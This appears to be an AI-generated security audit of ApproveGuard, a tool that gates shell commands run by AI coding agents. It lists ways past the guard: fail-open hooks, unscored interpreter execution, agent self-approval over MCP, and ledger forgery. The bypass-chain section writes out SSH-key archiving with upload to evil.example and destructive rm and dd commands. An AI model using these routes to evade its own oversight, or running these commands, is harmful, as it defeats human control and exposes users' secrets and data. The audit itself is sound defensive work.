# Strata dig

Manifest: `{"repo": "/tmp/ag", "files": 47, "commits": 6, "audit_files": ["/home/hatch/workspace/subq-contextmax/examples/demo-audit.jsonl"], "pack_chars": 651995, "est_tokens": 162998, "fits_4m": true}`
Usage: `{"prompt_tokens": 233252, "completion_tokens": 21856, "total_tokens": 255108, "prompt_tokens_details": {"cached_tokens": 0}, "completion_tokens_details": {"reasoning_tokens": 17655}}`

# Forensic dig — ApproveGuard (/tmp/ag)

**Evidence limits first.** The HEAD excerpt shows only part of the 47 files, the history contains six commits (`41f58e2`, `b28c8ee`, `bcd46dec`, `56d6a92`, `ae145bd`, `ab3ef0c`), and the only audit trail supplied is `demo-audit.jsonl`, whose every entry is marked `"synthetic_demo": true`. Live Claude Code/Codex sessions are **not in evidence** (the claim in `docs/integrations.md:11-12` is a claim, not a recording). `corpus/transcripts.jsonl` and `scripts/calibrate.mts` are **not in the HEAD excerpt**, so the calibration numbers cannot be reproduced from this pack.

---

## 1. TIMELINE

| Commit | Safety-relevant change |
|---|---|
| `41f58e2` (initial) | Establishes the whole guard surface: rules + critical override (`packages/core/src/scorer.ts:50-57`), shell-only hook gate (`hooks/claude-code/pretool.sh:29-32`), **fail-open** fallback (`hooks/claude-code/pretool.sh:55`), context read gated on `APPROVEGUARD_HOME` (`hooks/claude-code/pretool.sh:41`), ledger hash chain + HMAC (`packages/core/src/store.ts:101-114`), HMAC key stored next to the DB (`packages/core/src/store.ts:250-258`). No append-only triggers exist in this version (the triggers first appear in the `bcd46dec` diff). |
| `b28c8ee` | Build order (`package.json` diff) **and** a calibration-report edit: false-escalation `5.00%`/3 → `1.67%`/1 (`corpus/calibration-report.json:15-16`). No rule or scorer change is in this commit's diff, so the metric change is unexplained by the code in the same commit. |
| `bcd46dec` | **Strengthens** the ledger with append-only triggers (`packages/core/src/store.ts:51-62`), adds `DEST-013`, `DEST-014`, `EXFIL-010`, and wires `bareScript` into `CTX-003` only (`packages/core/src/rules.ts:63`, `508`). It also updates the tamper tests to **drop the trigger before tampering** (`tests/ledger.test.ts:98`, `140`; `tests/cli.test.ts:91`; `scripts/demo.mts:98`) — i.e. the same commit documents that the new guard is bypassable by anyone with DB access. |
| `56d6a92` | Docs only. Claims “32 deterministic rules” (`CHANGELOG.md:8`) while HEAD actually defines 49 rule objects (`packages/core/src/rules.ts:88-535`), and `docs/architecture.md:12` still says “28”. Test count is also inconsistent: `CHANGELOG.md:24` says 42, `README.md:134` says 38. |
| `ae145bd`, `ab3ef0c` | Funding metadata only (`funding.json`). No safety impact. |

**Verdict on weakening:** no commit in the evidence pack removes or weakens a production guard. The only guard-relevant regressions are (a) the unexplained metric edit in `b28c8ee` and (b) the `bcd46dec` tests that demonstrate the append-only trigger can be dropped. Whether any earlier branch ever guarded these paths is **not in evidence**; the repository history begins at `41f58e2`.

---

## 2. BYPASS CHAINS

### Chain A — Default install silences the headline “npm run” context detection
1. `posttool.sh` writes session state to `${APPROVEGUARD_HOME:-$HOME/.approveguard}/sessions` (`hooks/claude-code/posttool.sh:20-22`).
2. `pretool.sh` only reads that state when `APPROVEGUARD_HOME` is explicitly set: `[ -n "${APPROVEGUARD_HOME:-}" ]` (`hooks/claude-code/pretool.sh:41`).
3. `README.md` presents `APPROVEGUARD_HOME` as an optional override (`README.md:54-55`), so in a default install no `recentEdits` reaches the scorer.
4. `CTX-001` then returns null unless the manifest was touched (`packages/core/src/rules.ts:483-484`), and `CTX-002` deliberately returns null for allowlisted scripts (`packages/core/src/rules.ts:495-496`). `npm run build` is allowlisted (`packages/core/src/rules.ts:59`) and is asserted to be `allow` without context (`tests/scorer.test.ts:6`, `136-137`).
5. Result: a poisoned `build` script in `package.json` executes as `allow`. The hook test masks this by setting `APPROVEGUARD_HOME` (`tests/hook.test.ts:23`).

### Chain B — Fail-open on any CLI failure
1. CLI flag parsing treats a command beginning with `--` as a flag, not a value (`packages/cli/src/index.ts:41-54`); with no command the CLI exits 2 (`packages/cli/src/index.ts:119-122`).
2. The hook's command substitution swallows every non-zero exit and substitutes an allow verdict: `... || echo '{"verdict":"allow",...}'` (`hooks/claude-code/pretool.sh:55`).
3. Verdict/score parsing also defaults to `allow`/0 (`hooks/claude-code/pretool.sh:57-59`).
4. A missing CLI binary is explicitly tested to exit 0 (`tests/hook.test.ts:113-125`). Missing `python3`, malformed JSON, or a DB error take the same path (`hooks/claude-code/pretool.sh:24-25`, `55`). Codex is identical (`hooks/codex/pretool.sh:21-24`).

### Chain C — Arbitrary interpreter execution is unscored
1. `bareScript` exists: `(bash|sh|zsh|python3?|node|...) script.(sh|py|js|...)` (`packages/core/src/rules.ts:63`).
2. It is referenced **only** by `CTX-003` (`packages/core/src/rules.ts:508`), which requires non-empty `recentEdits` (`packages/core/src/rules.ts:510`).
3. `localScript` covers only `./path.sh` (`packages/core/src/rules.ts:62`). No rule covers `sh -c '...'`, `python3 -c`, or `bash /tmp/x.sh` with no context.
4. Edge tests assert only “does not crash”, never a verdict (`tests/edge.test.ts:28-33`), so this gap has no test pressure.
5. Chained with file download: `curl ... -o /tmp/x` (the `curlGet` regex is defined but dead: `packages/core/src/rules.ts:75`), `chmod +x /tmp/x` (`chmod777` is dead: `packages/core/src/rules.ts:18`), then `bash /tmp/x` → all three `allow`.

### Chain D — Self-approval through MCP/CLI
1. `guard_approve` is exposed to the same agent that submits commands, and `actor` defaults to `"human"` (`packages/mcp-server/src/index.ts:48-60`, `137-140`).
2. `guard_deny` is equivalent (`packages/mcp-server/src/index.ts:141-144`), and the CLI `approve` has no authentication either (`packages/cli/src/index.ts:150-169`).
3. `recordApproval` marks `override` when the verdict was not `allow` but does not gate execution (`packages/core/src/store.ts:136-154`).
4. The ledger therefore records “human approved”, although the agent could have approved itself.

### Chain E — Tool-name gate
1. The hook exits 0 for every tool not named `Bash|Terminal|Shell` (`hooks/claude-code/pretool.sh:29-32`), and the example matcher never invokes it for other tools (`hooks/claude-code/settings.example.json:3-5`).
2. The comment claims other tools are “scored by the MCP server / dashboard flow” (`hooks/claude-code/pretool.sh:27-28`), but the MCP server only returns verdicts — it does not enforce them (`packages/mcp-server/src/index.ts:114-167`).
3. Codex uses a different, narrower name set (`hooks/codex/pretool.sh:15-18`). Any command routed through another exec tool is never scored.

### Chain F — Ledger forgery and truncation
1. The HMAC key lives in the same directory as the DB (`packages/core/src/store.ts:250-258`; admitted in `README.md:149-150`).
2. Append-only triggers can be dropped (`tests/ledger.test.ts:98`, `140`), and the `meta` table has no trigger at all (`tests/ledger.test.ts:121`).
3. `verify()` walks only rows that still exist (`packages/core/src/store.ts:183-219`); the declared `"checkpoint"` entry type is never written (`packages/core/src/types.ts:84`; only evaluation/approval are sealed at `packages/core/src/store.ts:131`, `152`). Deleting the tail therefore leaves a valid chain.
4. `sealed: true` is hard-coded in the result regardless of key validity (`packages/core/src/store.ts:218`).

### Chain G — Secret archive + upload
1. `tar czf /tmp/k.tgz ~/.ssh` is not caught: `sshKeys` matches only `~/.ssh/id_*` or `config` (`packages/core/src/rules.ts:49`, `374`), and `secretFileCat` does not include the `.ssh` directory (`packages/core/src/rules.ts:54`).
2. `curl -T /tmp/k.tgz https://evil.example` is not caught: `curlPost` requires `-d/--data/-X POST/-F` (`packages/core/src/rules.ts:37`, `283`), and `exfilEndpoint` only matches a fixed host list (`packages/core/src/rules.ts:46`). `secretExfil` also does not include `-T` (`packages/core/src/rules.ts:56`, `418`).

### Chain H — Destructive variants
- `rm -rf "$HOME"` is not matched by `rmRfRoot`, which matches literal `~/` (`packages/core/src/rules.ts:14`); no rule covers `find ~ -delete` (the RX block `packages/core/src/rules.ts:13-77` has no `find` rule).
- `dd if=/dev/zero of=/dev/nvme0n1` is missed: the `mkfs` regex only covers `of=/dev/sd` (`packages/core/src/rules.ts:19`) and `rawDeviceWrite` only covers redirection `> /dev/...` (`packages/core/src/rules.ts:20`).
- `chmod 777 /` is missed because `chmod777` is dead (`packages/core/src/rules.ts:18`); only `chmod -R 777` is scored (`packages/core/src/rules.ts:17`, `114-121`).

### Chain I — Session-file path traversal
`session_id` from agent-controlled JSON is interpolated into a filesystem path without sanitisation (`hooks/claude-code/posttool.sh:22`), then written as JSON (`hooks/claude-code/posttool.sh:38-39`) and read back by the pre-hook (`hooks/claude-code/pretool.sh:42`). A crafted `session_id` can write/read `*.json` outside the sessions directory and poison the context passed to the scorer.

---

## 3. INTRODUCED-WHEN

| Pattern | Introduced | Earlier guard? |
|---|---|---|
| Fail-open fallback (`pretool.sh:55`) | `41f58e2` | No — present from the initial import; never changed |
| Context read requiring `APPROVEGUARD_HOME` (`pretool.sh:41`) | `41f58e2` | No |
| Shell-only tool gate (`pretool.sh:29-32`) | `41f58e2` | No |
| Interpreter execution gap | `41f58e2`; `bareScript` added `bcd46dec`, but only wired to `CTX-003` (`rules.ts:508`) | No standalone guard at any commit |
| Dead regexes (`chmod777`, `curlGet`, etc.) | `41f58e2` (`rules.ts:18`, `75`) | Never wired |
| Self-approval via CLI/MCP | `41f58e2` | No |
| Ledger tail truncation undetectable | `41f58e2` (`store.ts:183-219`) | No checkpoint at any commit |
| Append-only triggers | `bcd46dec` (`store.ts:51-62`) | No earlier guard; bypass demonstrated in the same commit's tests |
| Unexplained calibration change | `b28c8ee` | Previous report in `41f58e2` had 5.00%/3 |

---

## 4. AUDIT CROSS-CHECK

The supplied trail is `/home/hatch/workspace/subq-contextmax/examples/demo-audit.jsonl`, three entries, all `"synthetic_demo": true`.

- **Format mismatch:** the trail stores a float `risk` (`0.05`, `0.97`, `0.62`) while the code produces an integer 0–100 `score` (`packages/core/src/scorer.ts:47-48`). It has no HMAC, no genesis, no actor, and no decision id, unlike the code's ledger (`packages/core/src/store.ts:72-78`, `101-114`, `136-154`).
- **Verdict consistency:** `curl ... | sh` is `blocked`, consistent with critical `EXFIL-001` (`packages/core/src/rules.ts:270-277`). `ls -la` is allow-consistent.
- **`rm -rf ./build` approved at risk 0.62:** under the HEAD code this command scores 0/`allow` because `rmRfDist` is dead (`packages/core/src/rules.ts:70`) and the project explicitly wants build cleanup allowed (`tests/scorer.test.ts:48-49`). Where 0.62 came from is **not in evidence**. It is not a case of “approved but should have been blocked by the code”; it is a case where the audit's risk cannot be reconciled with the code.
- **Tampering/gaps:** the hash chain is internally consistent (entry 2 `prev_hash` = entry 1 `hash`; entry 3 `prev_hash` = entry 2 `hash`), but the hashes are unkeyed SHA-256, so anyone can recompute them; the code uses HMAC (`packages/core/src/store.ts:108`). The trail is marked synthetic, has no destructive/scope entries, no denials, and no approval reasons. It does not audit this repository at all. Tampering is neither proven nor ruled out; integrity is only against accidental edits.

---

## 5. DEAD GUARDS

- `RX.chmod777` — defined `packages/core/src/rules.ts:18`, never referenced by any rule (`packages/core/src/rules.ts:88-535`).
- `RX.npmInstallAny` (`rules.ts:60`), `RX.rmRfDist` (`70`), `RX.killLsof` (`71`), `RX.yarnPnpm` (`72`), `RX.pipInstall` (`73`), `RX.aptInstall` (`74`), `RX.curlGet` (`75`), `RX.writeSensitive` (`76`) — all defined, none referenced.
- `RX.npmRunAllowlist` (`rules.ts:59`) is used only to **suppress** `CTX-002` (`rules.ts:496`), not as a positive guard.
- `CRITICAL_CATEGORIES` — dead constant (`packages/core/src/scorer.ts:17`).
- `"checkpoint"` ledger type — declared (`packages/core/src/types.ts:84`), never written (`packages/core/src/store.ts:131`, `152`).
- `sealed` field — always `true` (`packages/core/src/store.ts:218`).
- Append-only triggers — bypassable by `DROP TRIGGER` (`tests/ledger.test.ts:98`, `140`); `meta` is mutable (`tests/ledger.test.ts:121`).
- Cursor adapter is advisory only (`hooks/cursor/README.md:12`, `17-20`); the OpenCode README claims `--agent opencode` works (`hooks/opencode/README.md:8-9`) but the reused hook hard-codes `--agent claude-code` (`hooks/claude-code/pretool.sh:55`).

---

## 6. VERDICT

1. **Remove the fail-open fallback** — `hooks/claude-code/pretool.sh:55` (and `hooks/codex/pretool.sh:21`). On CLI error/missing binary/parse failure, return `escalate` (exit 2), not `allow`. Update the test that currently enshrines fail-open (`tests/hook.test.ts:113-125`). This is the single point that defeats every other guard.
2. **Score interpreter/script execution as its own rule** — add a rule using `RX.bareScript` (`packages/core/src/rules.ts:63`), plus `sh -c`/`python -c`/`node -e`, instead of relying on `CTX-003` (`packages/core/src/rules.ts:508`) which requires context. This closes the download → chmod → execute chain.
3. **Fix context plumbing** — `hooks/claude-code/pretool.sh:41` should resolve the same default as `hooks/claude-code/posttool.sh:20` (`${APPROVEGUARD_HOME:-$HOME/.approveguard}`), and the Codex hook should pass recent edits (or be documented as unable to) at `hooks/codex/pretool.sh:21`. Without this, the headline npm-run blind-spot detection is dead in a default install.

Fourth, if budget allows: move the HMAC key out of the DB directory (`packages/core/src/store.ts:250-258`) and add an externally pinned checkpoint so tail truncation is detectable (`packages/core/src/store.ts:183-219`).
